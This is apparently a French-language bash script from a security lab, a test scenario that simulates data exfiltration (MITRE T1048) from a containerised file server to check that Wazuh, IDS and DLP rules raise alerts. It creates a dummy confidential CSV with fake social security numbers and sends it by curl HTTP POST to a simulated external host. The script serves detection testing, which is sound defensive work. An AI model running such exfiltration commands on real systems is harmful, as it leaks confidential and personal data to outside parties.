#!/bin/bash
# ==========================================================================
#  Scenario C - Exfiltration de donnees (MITRE ATT&CK T1048)
#  Meme intention que le test Atomic Red Team T1048 ("Exfiltration Over
#  Alternative Protocol") : SRV-LYON-FS01 envoie un fichier "confidentiel"
#  (marque + contenant un faux numero de securite sociale) vers une
#  destination externe non referencee, par HTTP POST.
#  Declenche :
#   - 9200011 (envoi sortant non reference) -> regle Wazuh 100210
#   - 9200020 / 9200021 (DLP : "confidentiel" / NIR) -> regle 100220
#   - correlation IDS/IPS + DLP -> regle 100240 (niveau 14)
# ==========================================================================
set -u
cd "$(dirname "$0")" && . ./lib.sh

TARGET=srv-lyon-fs01
banner "Scenario C : Exfiltration de donnees (T1048) depuis SRV-LYON-FS01"
SINCE=$(now_utc)

ext_sim_up || exit 1
info "Creation d'un fichier sensible factice et envoi (HTTP POST) vers $EXT_IP"
docker exec "$TARGET" bash -c "
  F=/srv/partage/Direction/export_clients_confidentiel.csv
  {
    echo 'CLASSIFICATION: CONFIDENTIEL - diffusion restreinte'
    echo 'nom;prenom;num_secu'
    echo 'Martin;Claire;2 85 06 75 116 258 42'
    echo 'Durand;Paul;1 90 12 2A 221 331 85'
  } > \$F
  # Plusieurs envois pour alimenter la correlation
  curl -s -o /dev/null -X POST --data-binary @\$F http://$EXT_IP/upload
  curl -s -o /dev/null -X POST --data-binary @\$F http://$EXT_IP/upload2
  rm -f \$F
  echo '  Fichier confidentiel envoye vers une destination non referencee.'
"
info "Attente des alertes dans Wazuh"
wait_alert 100210 "$SINCE" 60     # flux sortant vers destination non referencee
wait_alert 100220 "$SINCE" 60     # DLP : donnees sensibles sortantes
wait_alert 100240 "$SINCE" 90     # correlation IDS/IPS + DLP (niveau 14)
echo; recent_solaris "$SINCE"
ext_sim_down
